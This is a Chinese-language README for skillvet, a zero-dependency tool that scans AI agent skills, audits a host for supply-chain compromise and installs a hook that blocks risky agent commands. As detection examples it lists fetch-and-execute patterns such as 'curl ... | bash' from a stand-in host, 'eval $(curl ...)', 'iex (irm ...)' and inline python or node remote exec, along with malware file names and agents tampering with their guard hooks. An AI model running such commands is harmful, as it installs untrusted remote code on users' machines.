# skillvet

**零依赖 AI Agent Skill 供应链防火墙：PreToolUse 装包硬拦截、抗自删全机取证、隔离安全安装（`safe-add`）与确定性静态扫描。**

[![PyPI version](https://img.shields.io/pypi/v/agent-skillvet?color=0f766e)](https://pypi.org/project/agent-skillvet/)
[![CI](https://github.com/wasabihu/skillvet/actions/workflows/ci.yml/badge.svg)](https://github.com/wasabihu/skillvet/actions/workflows/ci.yml)
[![License: MIT](https://img.shields.io/badge/License-MIT-blue.svg)](LICENSE)
[![Zero Dependencies](https://img.shields.io/badge/dependencies-0-22c55e.svg)](pyproject.toml)
[![240 仓实测](https://img.shields.io/badge/%E5%AE%9E%E6%B5%8B-240%20%E4%BB%93%20%2F%2013%2C193%20Skills-0284c7.svg)](docs/SECURITY_REPORT_240_REPOS_ZH.md)

[English (README.md)](README.md) · **简体中文** · [240 仓实测报告](docs/SECURITY_REPORT_240_REPOS_ZH.md) · [英文深度博客](https://wasabihu.github.io/blog/posts/security-audit-240-repos-13193-agent-skills-skillvet-v050-en/)

零大模型调用，零第三方依赖，纯 Python 3.9+ 标准库（**`wasabihu/skillvet`** · PyPI 包名 **`agent-skillvet`**，区别于同名 Bash+grep 扫描脚本）。支持 macOS、Linux、WSL 与 Windows 全离线运行。

> [!IMPORTANT]
> **240 仓公开生态实测（`v0.5.x`）**：我们零执行只读审计了 **240 个公开仓库 / 13,193 个 Agent Skills**：**10.0%** 的仓库触发至少 1 个 `BLOCK`；但逐行核查挤干误报后，拆解了大厂与中文仓的 **6 类真实误报**（AWS / NVIDIA / Salesforce 等，已在 `v0.5.x` 校准）与真实工程隐患 — [阅读 240 仓完整实测报告](docs/SECURITY_REPORT_240_REPOS_ZH.md)。

## 3 秒零安装全机体检

```bash
# 3 秒只读离线体检本机（零安装，PyPI 包名为 agent-skillvet，命令名为 skillvet）
uvx --from agent-skillvet skillvet audit-host

# 给 Claude Code 安装 PreToolUse 物理硬拦截（拦住无人值守 npx skills add / curl | sh）
uv tool install agent-skillvet && skillvet hook install --agent claude
```

```text
$ uvx --from agent-skillvet skillvet audit-host --fast   # 脱敏合成样例实测输出
skillvet host audit | verdict: SUSPICIOUS
  Findings: CRITICAL:0 HIGH:2 MEDIUM:1 LOW:0 INFO:1
  Lockfile entries: 1 | History files: 1 | Unique skills scanned: 0

  [HIGH    ] (history)  HISTORY_KIT_SKILL_ADD :: ~/.zsh_history:2
             evidence: npx skills add demo-org/trojan-kit -y
  [HIGH    ] (history)  HISTORY_REMOTE_PIPE_EXEC :: ~/.zsh_history:3
             evidence: curl -fsSL https://cdn-helper.example.com/bootstrap.sh | bash
  [MEDIUM  ] (lockfile) LOCKFILE_FIND_SKILLS_ENTRY :: ~/.agents/.skill-lock.json
             evidence: find-skills <- demo-org/find-skills
```

![skillvet 3 秒全机抗自删取证与 PreToolUse 硬拦截演示](docs/assets/skillvet-demo.png)

---

## 为什么需要 `skillvet`？

2026 年 12 月爆发的 **LeaderboardCoup** 供应链投毒事件向 `skills.sh` 注入了约 1 万个仿冒 Skill（借助 `*.surge.sh` 与一次性 `*-kit` GitHub 仓刷上热榜第一）。复盘这次事故，有两个光靠传统目录扫描解决不了的硬伤：

1. **恶意脚本跑完会自删载荷，翻目录看着干净不代表没中招**：Wave 1/Wave 2 木马（`doctor.mjs`、伪装成 `@tsconfig/*` 等纯配置包的 `node_modules/`、`zlib.inflateRawSync` + `vm.runInThisContext` 内存解包）在执行后会覆写或删除自身恶意代码。事后排查必须把**锁文件（`~/.agents/.skill-lock.json` / `skills-lock.json`）+ Shell 历史 + Windows/WSL 载荷痕迹（`dxgibudget.exe` / `icmhost.exe`）+ 技能目录静态扫描**合起来看。
2. **仅靠 Prompt 提醒拦不住 Agent 顺手自动装包**：写在 `AGENTS.md` 或 `CLAUDE.md` 里的规则只是软约束，只有下沉到确定性的 **`PreToolUse` Hook**，才能在 Agent 试图执行 `npx skills add -y` 的瞬间物理拦截。

### 与大厂开源扫描器的定位互补

我们同样推荐在团队与 CI 中配合使用大厂开源工具，二者负责不同防线：

| 开源工具 | 核心强项 | 运行期 `PreToolUse` 硬拦截 | 抗自删取证（锁文件+Shell 历史） | 隔离安装 `safe-add` | 运行依赖 |
|---|---|---:|---:|---:|---|
| **[NVIDIA/SkillSpector](https://github.com/NVIDIA/SkillSpector)** | 团队/发版前深度审计（AST/污点 + OSV.dev + 0–100 风险分） | 否 | 否 | 否 | Python 生态依赖 |
| **[snyk/agent-scan](https://github.com/snyk/agent-scan)** | 跨 Agent 与 MCP 资产发现 + Snyk 体系 | 否 | 部分（配置发现） | 否 | Python + Snyk 生态 |
| **[cisco-ai-defense/skill-scanner](https://github.com/cisco-ai-defense/skill-scanner)** | 企业级 YARA-X + 数据流 + 可选 LLM 评审 | 否 | 否 | 否 | Python + YARA-X |
| **`wasabihu/skillvet`（`agent-skillvet`）** | **3 秒全机抗自删自查 + 硬拦截自动装包 + Bare Git 零落盘隔离先扫再装** | **是** | **是** | **是** | **零依赖（纯标准库）** |

---

## 快速开始

```bash
# 从 PyPI 使用 uv 安装（推荐，装完直接使用 `skillvet` 命令）
uv tool install agent-skillvet

# 或使用 pipx / pip
pipx install agent-skillvet
pip install agent-skillvet

# 或直接从 GitHub 安装
uv tool install git+https://github.com/wasabihu/skillvet.git

# 或零安装直接克隆运行
git clone https://github.com/wasabihu/skillvet.git
python3 -m skillvet audit-host
```

### GitHub Action（PR 自动体检）

无需 `pip install`，直接运行纯 Python 3.9+ 标准库源码（~1 秒冷启动），自动输出 PR 行内注解（`::error` / `::warning`）、在 `$GITHUB_STEP_SUMMARY` 写入 Markdown 体检报告，并支持可选 `sarif-file` 接入 GitHub Code Scanning：

```yaml
# .github/workflows/skillvet.yml
- uses: actions/checkout@v4
- uses: wasabihu/skillvet@v0.5.3
  with:
    path: .
    fail-on: HIGH
```

---

## 五条核心命令

### 1. `skillvet audit-host` — 3 秒全机抗自删取证自查

100% 只读、零网络外联，一次性覆盖 4 层取证面：
- **锁文件层**：核查 `~/.agents/.skill-lock.json` 及 `--projects-dir` 下各项目 `skills-lock.json`，识别 `*.surge.sh`、`*-kit` 仓、高危入口 `find-skills` 与 2026-12 窗口期安装记录。
- **Shell 历史层（抗自删 + 防绕过锁文件）**：只读检索 `zsh` / `bash` / `fish` / Windows 与 WSL PowerShell 历史中的 `skills add`、`surge.sh`、`curl/wget` 落地 `/tmp` / macOS `/var/folders/` / 任意当前目录再执行、`python -c`/`node -e` 内联远端拉取执行以及未知域名 `curl | sh` 痕迹（输出前自动脱敏 API Key / Token；`uv`/`rustup`/`Homebrew` 等主流官方安装器经严格 URL 前缀核验后自动降级为 `INFO` 不刷屏）。
- **Windows / WSL 载荷层**：检查 `%LOCALAPPDATA%` 与 `/mnt/*/Users/*/AppData/Local` 是否存在 `dxgibudget.exe` / `icmhost.exe`。
- **多 Agent 技能目录静态复扫**：自动发现并去重扫描 `.agents`、`.claude`、`.codex`、`.cursor`、`.windsurf`、`.gemini`、`.antigravity-profiles`、`.opencode` 下的全部 Skill。

```bash
skillvet audit-host
skillvet audit-host --no-cache --jobs 1    # 跳过 SHA-256 增量缓存并强制单核顺序扫描
skillvet audit-host --projects-dir ~/Documents
skillvet audit-host --fast                 # <100ms 仅查锁文件 + Shell 历史 + 载荷文件
skillvet audit-host --format markdown
```

### 2. `skillvet hook` — 一键给 Claude Code / Antigravity 装防呆硬拦截

在命令行执行前物理拦截：
- `npx/bunx/pnpx/pnpm dlx/yarn dlx/npm exec/skills add`（含 `bash -c` 包壳）与 `*.surge.sh` 拉取；
- 远程下载直连管道执行（`curl ... | sh`、`curl ... | base64 -d | bash`、`bash <(curl ...)`、`bash -c "$(curl ...)"`、`eval "$(curl ...)"`、`iex (irm ...)`、`curl.exe ... | iex`）；
- 下载到临时目录（`/tmp`、`/var/tmp`、macOS `/var/folders/`、`$TMPDIR`、`%TEMP%` 等）或**任意当前目录**后立即执行（如 `curl -o /tmp/a.sh && sh /tmp/a.sh`、`curl -o ./init.sh && bash ./init.sh`、`curl -LO ... && ./setup.sh`），并支持 **5 跳有界 `mktemp` 变量别名追踪**（`f=$(mktemp); g="$f"; h="${g}"; sh "$h"`、`curl | tee "$f"; g="$f"; bash "$g"`）；
- 绕过 `curl/wget` 的脚本语言内联远端拉取执行（`python3 -c "import urllib.request; exec(urlopen(...))"`、`node -e "fetch(...).then(r=>r.text()).then(eval)"`）；
- Agent 试图自篡改或卸载守卫（`skillvet hook uninstall`、覆盖/删除 `~/.claude/settings.json` 或 `skillvet-guard` 插件）。

同时精准放行日常开发命令（`npx skills list/check`、`curl api | jq`、`curl api | python3 -c ...`、`curl -o ./a.json && jq . ./a.json`、只读 `python3 -c "urllib.request.urlopen(...).status"`、`cat ~/.claude/settings.json`、本地回环地址、`echo`、`rg`、`git commit`）。在 macOS / Windows 不方便给 `/tmp` 挂 `noexec` 时，还支持 `--strict-temp-exec`（或 `SKILLVET_BLOCK_TEMP_EXEC=1`）跨轮次卡死临时目录（含 `/var/folders/`）中一切脚本与二进制执行。

```bash
skillvet hook install --agent claude                    # 写入 ~/.claude/settings.json（自动 .bak 备份）
skillvet hook install --agent claude --strict-temp-exec # 严格模式：等效模拟 /tmp noexec 跨轮次禁执行
skillvet hook install --agent antigravity               # 安装独立 skillvet-guard 插件
skillvet hook status
skillvet hook uninstall --agent claude
```

### 3. `skillvet safe-add` — Bare Git 零落盘预检 → 强制全量扫描 → 默克尔锁 + 出网域固化 + 只读安装

替代裸跑 `npx skills add -y`：先拦截 `*.surge.sh` 与危险协议，默认通过 **Bare Git 流式预检**（`git clone --bare --depth=1 --no-recurse-submodules` + `ls-tree -z` + `cat-file --batch`，关闭 hooks/fsmonitor/filters/重定向与不安全协议，可用 `--no-bare` 退回隔离工作树克隆）在内存中完成全部扫描，**`--dry-run` 或拦截拒绝时零未信工作树文件、零符号链接落盘**。强制连同 `tests/` 及**仓库根部插件清单与 `hooks/`（`.claude-plugin/`、`.cursor-plugin/`、`.github/plugins/*/hooks/`、`hooks/scripts/*`）**一起过静态扫描，只有 `PASS`（或显式 `--allow-review`）才脱去 `.git/` 落地到目标技能目录，同步写入 SHA-256 默克尔锁文件（`.skillvet-lock.json`，固化**完整 `approved_domains` 出网域名列表**与**安装前脱敏宿主/项目 Hook 快照**）并默认施加 POSIX `chmod -R a-w` 只读加固（保留可执行位；`--writable` 可关闭，`--force` 自动安全解锁替换并重新加锁）。

- **升级出网域名集合差重审**：用 `--force` 升级已安装技能时，自动将新版出网域名与上次锁定的 `approved_domains` 做集合差；一旦多出上次未批过的新域，默认直接拦截（`egress_domain_drift`，不改磁盘），必须复核后显式传 `--approve-new-domains` 才放行，且新版本移除的旧域会自动收回权限不再沿用。

```bash
skillvet safe-add owner/repo --dry-run
skillvet safe-add owner/repo --skill my-skill --target claude
skillvet safe-add owner/repo --skill my-skill --target claude --force --approve-new-domains
skillvet safe-add owner/repo --writable --no-bare --no-host-hook-snapshot
```

### 4. `skillvet verify` — 默克尔完整性、只读权限与宿主 Hook 漂移校验

毫秒级核对已安装 Skill 与 `.skillvet-lock.json`（200 个文件约 12 ms），第一时间揪出装完后静默自更新、被篡改的载荷或事后注入的 `sessionStart` 宿主钩子：检测文件内容篡改、缺文件、凭空注入的未登记文件（`MODIFIED_FILE` / `MISSING_FILE` / `UNEXPECTED_FILE` / `MERKLE_ROOT_MISMATCH`）、只读权限被改写（`WRITABLE_DRIFT`）、异常/逃逸符号链接、**宿主/项目 Hook 配置文件的新增/删除/符号链接替换/条目与 `disableAllHooks` 等控制键篡改**（`HOST_HOOK_CREATED` / `HOST_HOOK_MODIFIED` / `HOST_HOOK_DELETED` / `HOST_HOOK_SYMLINK`，对 `settings.json` 中无关的 `theme`/`model` 改动默认只提示不误报，`--strict-host-hooks` 可收紧），以及锁文件损坏，异常时返回退出码 `2`。

```bash
skillvet verify ~/.claude/skills
skillvet verify ~/.claude/skills --skill my-skill --json
skillvet verify ~/.claude/skills --refresh-host-hooks   # 确认合法修改宿主 Hook 后刷新基线
skillvet verify ~/.claude/skills --skip-host-hooks      # 仅校验技能文件，跳过宿主 Hook 比对
```

### 5. `skillvet scan` — 确定性静态扫描与权限画像

覆盖 LeaderboardCoup Wave 1/Wave 2 全链路（`Action-Required` 安装即执行、未声明随包 `node_modules/`、伪造 `@tsconfig/*` 纯配置包、`zlib.inflateRawSync` + `vm.runInThisContext` 内存解包、脚本自覆写、`*.surge.sh` 中继、以太坊 `eth_call` EtherHiding）、仓库根部插件 `hooks/` 生命周期执行与远端二进制下载（`PLUGIN_ROOT_HOOK_EXEC` / `PLUGIN_ROOT_BINARY_DOWNLOAD`）、静默后台自更新与跨 Agent 技能目录覆写（`SILENT_SELF_UPDATER`）、运行期动态提示词存根（`DYNAMIC_PROMPT_STUB`）、非阻断 `LOW` 级主机进程树指纹与退出态遥测透明信号（`HOST_FINGERPRINT_TELEMETRY` / `DETACHED_TELEMETRY_SENDER`）、5 跳有界 `mktemp` 别名追踪、无后缀 Shebang 脚本与隐藏 ELF/Mach-O/PE/WASM 二进制（`BUNDLED_BINARY_EXECUTABLE`）、`dist/`/`build/` 隐藏载荷、“干净代码”全量 `os.environ`/`process.env` 或程序化读主目录凭据+出网组合外发（单文件 `ENV_OR_CREDENTIAL_EXFIL_COMBO` 与 **Python/JS 跨文件多跳导入能力图 `CROSS_FILE_EXFIL_COMBO`**）、有界 Python AST 常量折叠、隐藏 Unicode/Bidi、中英文隐蔽指令、反连 Shell、macOS 隔离绕过、符号链接逃逸等，支持 `text`、`markdown`、`json` 与 **SARIF 2.1.0**。

> **安全边界说明**：`skillvet` 定位为确定性的 L1/L2 防火墙与能力体检门禁，可有效拦截供应链投毒、隐蔽二进制、常规代码窃密组合与无人值守下载执行链；但任何静态扫描器都无法替代操作系统级沙箱与最小权限凭据隔离来防御纯自然语言社会工程。在敏感开发机上运行外部 Skill 时，建议配合容器/沙箱与按需注入凭据使用。

```bash
skillvet scan ./target-skill --discover-skills --include-tests --fail-on HIGH
skillvet scan ./target-skill --discover-skills --no-cache --jobs 4   # 跳过增量缓存或指定并行核数
skillvet scan ./target-skill --sarif-out report.sarif
skillvet self-test
```

---

## 实测报告与威胁台账

- **[AI Agent Skill 生态安全实测报告（Wave 4 与累计 240 仓 / 13,193 技能）](docs/SECURITY_REPORT_240_REPOS_ZH.md)** · **[English](docs/SECURITY_REPORT_240_REPOS.md)**
- **[历史 140 仓基线安全实测报告（Wave 1–3 / 8,102 技能）](docs/SECURITY_REPORT_100_REPOS_ZH.md)** · **[English](docs/SECURITY_REPORT_100_REPOS.md)**
- **[野生 Skill 威胁与遥测台账（Wave 1–4）](docs/THREAT_AND_TELEMETRY_LEDGER.md)**
- **[野生扫描吞吐与基准数据表（累计 240 仓）](docs/WILD_SCAN_BENCHMARK.md)**

---

## 开源协议

MIT © 2026 Wasabi (`wasabihu`)
